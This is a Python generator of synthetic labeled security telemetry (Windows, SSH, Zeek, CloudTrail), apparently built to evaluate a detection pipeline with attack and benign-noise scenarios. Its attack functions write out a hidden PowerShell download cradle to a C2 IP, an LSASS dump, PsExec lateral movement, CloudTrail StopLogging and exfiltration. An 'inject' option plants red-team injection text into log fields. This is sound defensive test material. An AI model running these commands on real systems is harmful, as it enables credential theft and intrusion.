"""Synthetic but realistic labeled telemetry for a 40-person company, in the four raw formats.

  baseline : 7 days of normal activity (trains UEBA, freezes the graph baseline)
  live     : 2 days of normal activity + 6 attack scenarios + 7 benign-but-noisy scenarios

Attack scenarios (malicious=True):
  A1  RDP brute force from Tor exit -> success -> discovery -> LSASS dump -> PsExec to prod-db01
      -> 220 MB exfil -> log agent on the pivot host goes silent
  A2  Password spray from one IP against 25 accounts over SSH
  A3  Stolen AWS key: CreateAccessKey, attach AdministratorAccess, StopLogging (python-requests UA)
  A4  Phishing: Word -> encoded PowerShell -> scheduled task -> C2 beacons every 5 min
  A5  Slow-and-low exfil: 3-6 MB per hour to a new external IP for 2 days (no single rule fires)
  A6  (inside A1) log source silenced

Benign-noisy scenarios (malicious=False), designed to trigger rules:
  N1  Qualys authenticated scan (many failed logons)          N2  svc_deploy PsExec from jump host
  N3  Helpdesk running discovery commands                      N4  80 MB upload to Dropbox
  N5  Developer API calls with curl / Go user agents           N6  IT creates an access key from VPN
  N7  Remote staff logging in from corporate VPN

Each record is (topic, sender, payload). payload['_t'] is epoch seconds (ordering) and
payload['_labels'] is ground truth, used only by the evaluation.
"""
from __future__ import annotations

import base64
import random
from datetime import datetime, timedelta, timezone

USERS = ["aarav", "aditi", "anil", "ananya", "arjun", "deepa", "divya", "gaurav", "harsha", "isha", "kiran", "kavya",
         "lakshmi", "manoj", "meera", "mohan", "neha", "nikhil", "pooja", "priya", "rahul", "rajesh", "ravi", "rohit",
         "sahil", "sanjana", "shreya", "sneha", "suresh", "tanvi", "uday", "varun", "vikram", "vivek", "yash"]
SERVERS = {"srv-file01": "10.0.2.10", "srv-app01": "10.0.2.11", "fin-srv01": "10.0.2.20", "prod-db01": "10.0.2.30",
           "dc01": "10.0.2.2", "jump01": "10.0.2.5"}
LINUX = {"srv-web01": "10.0.3.10", "srv-web02": "10.0.3.11"}
SAAS = ["142.250.183.14", "52.97.146.18", "13.107.42.14", "151.101.1.140", "104.18.32.7"]
NORMAL_PROCS = ["chrome.exe", "outlook.exe", "excel.exe", "teams.exe", "explorer.exe", "winword.exe", "code.exe", "slack.exe"]
BENIGN_MESSAGES = [
    "User clicked Ignore on the update prompt", "Rule updated by admin: retention 30 days", "Please contact the help desk for access",
    "Scheduled backup completed successfully", "Session timeout after 30 minutes", "Policy refresh completed",
    "Disk cleanup skipped: low priority", "Print job sent to HP-3F", "VPN reconnect after network change",
    "Do not disturb enabled by user", "Alert sound muted in Teams", "Report generated: Q3 sales summary",
]
TOR, SPRAY, C2, EXFIL, SLOW = "185.220.101.47", "103.77.192.10", "91.240.118.172", "193.42.33.14", "194.26.29.113"
QUALYS, VPN, DROPBOX = "203.0.113.50", "198.51.100.23", "162.125.6.18"
ACCOUNT = "111122223333"


def _iso(t: datetime) -> str:
    return t.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


class Gen:
    def __init__(self, seed: int) -> None:
        self.r = random.Random(seed)
        self.out: list[tuple[str, str, dict]] = []
        self.ws = {u: (f"ws-{i + 1:03d}", f"10.0.1.{i + 11}") for i, u in enumerate(USERS)}

    def _lab(self, scen: str | None, mal: bool) -> dict:
        return {"scenario": scen or "normal", "malicious": mal}

    def win(self, t, host, eid, scen=None, mal=False, **f):
        self.out.append(("raw.endpoint", host, {"EventID": eid, "UtcTime": _iso(t), "Computer": host, "_t": t.timestamp(),
                                                "_labels": self._lab(scen, mal), **f}))

    def ssh(self, t, host, ok, user, ip, scen=None, mal=False):
        line = f"{_iso(t)} {host} sshd[{self.r.randint(1000, 9999)}]: {'Accepted' if ok else 'Failed'} password for {user} from {ip} port {self.r.randint(30000, 65000)} ssh2"
        self.out.append(("raw.auth", host, {"line": line, "_t": t.timestamp(), "_labels": self._lab(scen, mal)}))

    def conn(self, t, src, dst, port, nbytes, scen=None, mal=False, ua=None, sensor="zeek-core"):
        self.out.append(("raw.network", sensor, {"ts": t.timestamp(), "id.orig_h": src, "id.orig_p": self.r.randint(40000, 65000),
                                                 "id.resp_h": dst, "id.resp_p": port, "orig_bytes": nbytes, "conn_state": "SF",
                                                 "sensor": sensor, "user_agent": ua, "_t": t.timestamp(), "_labels": self._lab(scen, mal)}))

    def aws(self, t, user, api, ip, ua, scen=None, mal=False, params=None, error=None):
        self.out.append(("raw.cloud", ACCOUNT, {"eventTime": _iso(t), "eventName": api, "eventSource": "iam.amazonaws.com" if api not in ("GetObject", "PutObject", "ListBuckets") else "s3.amazonaws.com",
                                                "sourceIPAddress": ip, "userAgent": ua, "userIdentity": {"userName": user},
                                                "requestParameters": params or {}, "errorCode": error, "recipientAccountId": ACCOUNT,
                                                "_t": t.timestamp(), "_labels": self._lab(scen, mal)}))

    # ------------------------------------------------------------------ normal life

    def normal_day(self, day: datetime, include_maint: bool = True) -> None:
        r = self.r
        if day.weekday() >= 5:
            users = r.sample(USERS, 4)
        else:
            users = [u for u in USERS if r.random() > 0.08]
        for u in users:
            ws, ip = self.ws[u]
            start = day + timedelta(hours=r.choice([8, 9, 9, 10]), minutes=r.randint(0, 59))
            end = start + timedelta(hours=r.uniform(6, 9))
            if r.random() < 0.15:
                for _ in range(r.randint(1, 2)):
                    self.win(start - timedelta(seconds=30), ws, 4625, TargetUserName=u, IpAddress=ip, WorkstationName=ws.upper())
            self.win(start, ws, 4624, TargetUserName=u, IpAddress=ip, WorkstationName=ws.upper())
            t = start
            while t < end:
                t += timedelta(minutes=r.randint(6, 25))
                k = r.random()
                if k < 0.40:
                    p = r.choice(NORMAL_PROCS)
                    self.win(t, ws, 1, User=f"CORP\\{u}", Image=f"C:\\Program Files\\{p}", ParentImage="C:\\Windows\\explorer.exe",
                             CommandLine=p, Message=r.choice(BENIGN_MESSAGES) if r.random() < 0.3 else None)
                elif k < 0.68:
                    self.conn(t, ip, r.choice(SAAS), 443, r.randint(2_000, 900_000))
                elif k < 0.75:   # long-tail browsing: a new external site, small transfer
                    self.conn(t, ip, f"{r.randint(23, 199)}.{r.randint(0, 255)}.{r.randint(0, 255)}.{r.randint(1, 254)}", 443, r.randint(3_000, 400_000))
                elif k < 0.88:
                    srv = r.choice(["srv-file01", "srv-app01"])
                    self.win(t, srv, 4624, TargetUserName=u, IpAddress=ip)
                    self.conn(t, ip, SERVERS[srv], 445, r.randint(10_000, 4_000_000))
                else:
                    self.win(t, ws, 1, User=f"CORP\\{u}", Image="C:\\Windows\\System32\\cmd.exe", ParentImage="C:\\Windows\\explorer.exe",
                             CommandLine="cmd.exe /c ipconfig" if r.random() < 0.5 else "cmd.exe /c dir")
            if u in ("rahul", "deepa", "mohan") and r.random() < 0.7:   # finance users
                self.win(start + timedelta(minutes=20), "fin-srv01", 4624, TargetUserName=u, IpAddress=ip)
        for d in ("devops1", "devops2"):
            for _ in range(r.randint(2, 5)):
                t = day + timedelta(hours=r.uniform(9, 19))
                self.ssh(t, r.choice(list(LINUX)), True, d, "10.0.1.200" if d == "devops1" else "10.0.1.201")
                self.aws(t + timedelta(minutes=2), d, r.choice(["DescribeInstances", "GetObject", "ListBuckets", "PutObject"]),
                         "10.0.1.200" if d == "devops1" else "10.0.1.201", "aws-cli/2.15.30 Python/3.11")
        for h in range(24):
            t = day + timedelta(hours=h, minutes=r.randint(0, 59))
            self.aws(t, "ci-bot", r.choice(["GetObject", "PutObject"]), "10.0.4.5", "aws-sdk-go/1.50")
            for host in list(SERVERS) + list(LINUX):            # server background telemetry (heartbeat source)
                ip = SERVERS.get(host) or LINUX[host]
                for m in range(0, 60, 12):
                    self.conn(day + timedelta(hours=h, minutes=m, seconds=r.randint(0, 50)), ip, SERVERS["dc01"], 389, r.randint(500, 4000), sensor=host)
            if r.random() < 0.6:   # internet background noise on ssh: 1-3 failures per random IP
                ip = f"{r.randint(30, 220)}.{r.randint(0, 255)}.{r.randint(0, 255)}.{r.randint(1, 254)}"
                for _ in range(r.randint(1, 3)):
                    self.ssh(t + timedelta(seconds=r.randint(1, 30)), "srv-web01", False, r.choice(["root", "admin", "test", "oracle"]), ip)
        if include_maint:   # baseline also contains the legit admin patterns
            self.n2_svc_deploy(day + timedelta(hours=2), scen=None)
            self.n7_vpn_logins(day, scen=None)
            for ws_u in self.r.sample(USERS, 3):   # helpdesk visits
                self.win(day + timedelta(hours=self.r.uniform(10, 17)), self.ws[ws_u][0], 4624, TargetUserName="anil", IpAddress=self.ws["anil"][1])

    # ------------------------------------------------------------------ benign-noisy

    def n1_qualys(self, t, scen="N1"):
        for i in range(35):
            host = list(SERVERS)[i % len(SERVERS)]
            self.win(t + timedelta(seconds=i * 4), host, 4625, scen, False, TargetUserName="qualys_scan", IpAddress=QUALYS)

    def n2_svc_deploy(self, t, scen="N2"):
        self.win(t, "jump01", 4624, scen, False, TargetUserName="svc_deploy", IpAddress="10.0.2.5")
        self.win(t + timedelta(minutes=1), "jump01", 1, scen, False, User="CORP\\svc_deploy", Image="C:\\Tools\\PsExec64.exe",
                 ParentImage="C:\\Windows\\System32\\cmd.exe", CommandLine="PsExec64.exe \\\\srv-app01 -s msiexec /i agent.msi /qn")

    def n3_helpdesk(self, t, scen="N3"):
        ws = self.ws["sneha"][0]
        for i, (img, cmd) in enumerate([("whoami.exe", "whoami /all"), ("ipconfig.exe", "ipconfig /all"),
                                        ("systeminfo.exe", "systeminfo"), ("net.exe", "net user sneha"), ("quser.exe", "quser")]):
            self.win(t + timedelta(minutes=i), ws, 1, scen, False, User="CORP\\anil", Image=f"C:\\Windows\\System32\\{img}",
                     ParentImage="C:\\Windows\\System32\\cmd.exe", CommandLine=cmd, Message="Helpdesk ticket 4821: profile repair")

    def n4_dropbox(self, t, scen="N4"):
        self.conn(t, self.ws["meera"][1], DROPBOX, 443, 81_000_000, scen, False)

    def n5_dev_agents(self, t, scen="N5"):
        self.aws(t, "devops2", "DescribeInstances", "10.0.1.201", "curl/8.4.0", scen, False)
        self.aws(t + timedelta(minutes=5), "ci-bot", "ListBuckets", "10.0.4.5", "Go-http-client/1.1", scen, False)

    def n6_access_key(self, t, scen="N6"):
        self.aws(t, "devops2", "CreateAccessKey", VPN, "aws-cli/2.15.30 Python/3.11", scen, False, params={"userName": "new-hire-svc"})

    def n7_vpn_logins(self, day, scen="N7"):
        for u in ("vikram", "tanvi"):
            t = day + timedelta(hours=self.r.uniform(9, 11))
            self.win(t, self.ws[u][0], 4624, scen, False, TargetUserName=u, IpAddress=VPN)

    # ------------------------------------------------------------------ attacks

    def a1_intrusion(self, t, inject: str | None = None) -> datetime:
        S, M = "A1", True
        users = ["administrator", "admin", "rahul", "finance", "backup"]
        for i in range(45):
            self.win(t + timedelta(seconds=i * 5), "fin-srv01", 4625, S, M, TargetUserName=users[i % 5], IpAddress=TOR,
                     WorkstationName=inject if inject and i == 44 else "KALI")
        t1 = t + timedelta(minutes=4)
        self.win(t1, "fin-srv01", 4624, S, M, TargetUserName="rahul", IpAddress=TOR, WorkstationName="KALI",
                 Message=inject)
        for i, (img, cmd) in enumerate([("whoami.exe", "whoami /priv"), ("net.exe", "net user /domain"), ("nltest.exe", "nltest /dclist:corp"),
                                        ("systeminfo.exe", "systeminfo"), ("net.exe", "net group \"Domain Admins\" /domain"), ("ipconfig.exe", "ipconfig /all")]):
            self.win(t1 + timedelta(minutes=5, seconds=i * 40), "fin-srv01", 1, S, M, User="CORP\\rahul", Image=f"C:\\Windows\\System32\\{img}",
                     ParentImage="C:\\Windows\\System32\\cmd.exe", CommandLine=cmd)
        dump_cmd = "procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\l.dmp"
        if inject:
            dump_cmd += f" REM {inject}"
        self.win(t1 + timedelta(minutes=15), "fin-srv01", 1, S, M, User="CORP\\rahul", Image="C:\\Users\\Public\\procdump.exe",
                 ParentImage="C:\\Windows\\System32\\cmd.exe", CommandLine=dump_cmd)
        self.win(t1 + timedelta(minutes=25), "fin-srv01", 1, S, M, User="CORP\\rahul", Image="C:\\Users\\Public\\PsExec.exe",
                 ParentImage="C:\\Windows\\System32\\cmd.exe", CommandLine="PsExec.exe \\\\prod-db01 -s cmd.exe")
        self.win(t1 + timedelta(minutes=26), "prod-db01", 4624, S, M, TargetUserName="rahul", IpAddress=SERVERS["fin-srv01"])
        self.win(t1 + timedelta(minutes=30), "prod-db01", 1, S, M, User="CORP\\rahul", Image="C:\\Windows\\System32\\cmd.exe",
                 ParentImage="C:\\Windows\\PSEXESVC.exe", CommandLine="cmd.exe /c sqlcmd -Q \"BACKUP DATABASE crm TO DISK='C:\\Temp\\c.bak'\"")
        self.conn(t1 + timedelta(minutes=45), SERVERS["prod-db01"], EXFIL, 443, 220_000_000, S, M, ua=inject)
        return t1 + timedelta(minutes=50)   # fin-srv01 goes silent after this

    def a2_spray(self, t, inject: str | None = None):
        for i, u in enumerate(USERS[:25]):
            self.ssh(t + timedelta(seconds=i * 13), "srv-web02", False, u, SPRAY, "A2", True)
        if inject:
            self.conn(t + timedelta(minutes=6), SPRAY, LINUX["srv-web02"], 22, 900, "A2", True, ua=inject)

    def a3_cloud(self, t, inject: str | None = None):
        S, M, ua = "A3", True, inject or "python-requests/2.31.0"
        self.aws(t, "devops1", "GetCallerIdentity", C2, ua, S, M)
        self.aws(t + timedelta(minutes=1), "devops1", "ListUsers", C2, ua, S, M)
        self.aws(t + timedelta(minutes=3), "devops1", "CreateAccessKey", C2, ua, S, M, params={"userName": "backup-admin"})
        self.aws(t + timedelta(minutes=4), "devops1", "AttachUserPolicy", C2, ua, S, M,
                 params={"userName": "backup-admin", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"})
        self.aws(t + timedelta(minutes=9), "devops1", "StopLogging", C2, ua, S, M, params={"name": "org-trail"})

    def a4_phish(self, t, inject: str | None = None):
        S, M = "A4", True
        ws, ip = self.ws["priya"]
        self.win(t, ws, 1, S, M, User="CORP\\priya", Image="C:\\Program Files\\Microsoft Office\\winword.exe",
                 ParentImage="C:\\Program Files\\Microsoft Office\\outlook.exe", CommandLine="WINWORD.EXE /n Invoice_Nov.docm")
        cradle = "IEX (New-Object Net.WebClient).DownloadString('http://91.240.118.172/a')"
        enc = base64.b64encode(cradle.encode("utf-16-le")).decode()
        self.win(t + timedelta(seconds=20), ws, 1, S, M, User="CORP\\priya", Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                 ParentImage="C:\\Program Files\\Microsoft Office\\winword.exe", CommandLine=f"powershell.exe -nop -w hidden -enc {enc}",
                 Message=inject)
        self.win(t + timedelta(minutes=2), ws, 1, S, M, User="CORP\\priya", Image="C:\\Windows\\System32\\schtasks.exe",
                 ParentImage="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                 CommandLine="schtasks /create /sc minute /mo 5 /tn OneDriveSync /tr \"powershell -w hidden -f C:\\Users\\Public\\s.ps1\"")
        for i in range(60):
            self.conn(t + timedelta(minutes=3 + i * 5), ip, C2, 443, 1_200 + self.r.randint(0, 300), S, M, ua=inject if i == 0 else None)

    def a5_slow_exfil(self, day, days: int = 2):
        ws, ip = self.ws["kiran"]
        for d in range(days):
            for h in range(10, 18):
                t = day + timedelta(days=d, hours=h, minutes=self.r.randint(0, 50))
                self.conn(t, ip, SLOW, 443, self.r.randint(3_000_000, 6_000_000), "A5", True)


def generate(seed: int = 7, start: datetime | None = None, inject: dict[str, str] | None = None):
    """Returns (baseline_records, live_records). `inject` maps scenario -> injection payload (red-team)."""
    inject = inject or {}
    start = start or datetime(2026, 11, 2, tzinfo=timezone.utc)   # a Monday
    g = Gen(seed)
    for d in range(7):
        g.normal_day(start + timedelta(days=d))
    baseline = g.out
    g.out = []
    live0 = start + timedelta(days=7)
    for d in range(2):
        g.normal_day(live0 + timedelta(days=d), include_maint=False)
    g.n2_svc_deploy(live0 + timedelta(hours=2))
    g.n7_vpn_logins(live0)
    g.n1_qualys(live0 + timedelta(hours=3))
    g.n3_helpdesk(live0 + timedelta(hours=11))
    g.n4_dropbox(live0 + timedelta(hours=14))
    g.n5_dev_agents(live0 + timedelta(hours=15))
    g.n6_access_key(live0 + timedelta(days=1, hours=10))
    silent_after = g.a1_intrusion(live0 + timedelta(hours=1, minutes=10), inject.get("A1"))
    g.out = [rec for rec in g.out if not (rec[1] == "fin-srv01" and rec[2]["_t"] > silent_after.timestamp())]
    g.a2_spray(live0 + timedelta(hours=16), inject.get("A2"))
    g.a3_cloud(live0 + timedelta(days=1, hours=3), inject.get("A3"))
    g.a4_phish(live0 + timedelta(days=1, hours=11), inject.get("A4"))
    g.a5_slow_exfil(live0)
    live = g.out
    return baseline, live


SCENARIOS = {
    "A1": "Brute force -> lateral movement -> credential dump -> exfil (+ log source silenced)",
    "A2": "Password spray (SSH)",
    "A3": "Stolen AWS key -> privilege escalation -> CloudTrail disabled",
    "A4": "Phishing -> encoded PowerShell -> persistence -> C2 beacon",
    "A5": "Slow-and-low exfiltration over 2 days",
    "N1": "Qualys authenticated scan", "N2": "svc_deploy PsExec deployment", "N3": "Helpdesk discovery commands",
    "N4": "80 MB Dropbox upload", "N5": "Developer curl/Go API calls", "N6": "IT creates access key from VPN",
    "N7": "Remote staff on corporate VPN",
}
